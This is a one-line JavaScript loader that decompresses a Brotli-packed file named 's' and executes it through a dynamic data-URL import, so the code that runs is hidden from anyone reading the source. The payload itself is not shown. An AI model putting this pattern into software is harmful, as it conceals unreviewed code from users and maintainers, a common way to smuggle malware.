import{readFileSync as r}from'node:fs';import{brotliDecompressSync as b}from'node:zlib';await import('data:text/javascript,'+encodeURIComponent(b(r(new URL('s',import.meta.url))).toString()))
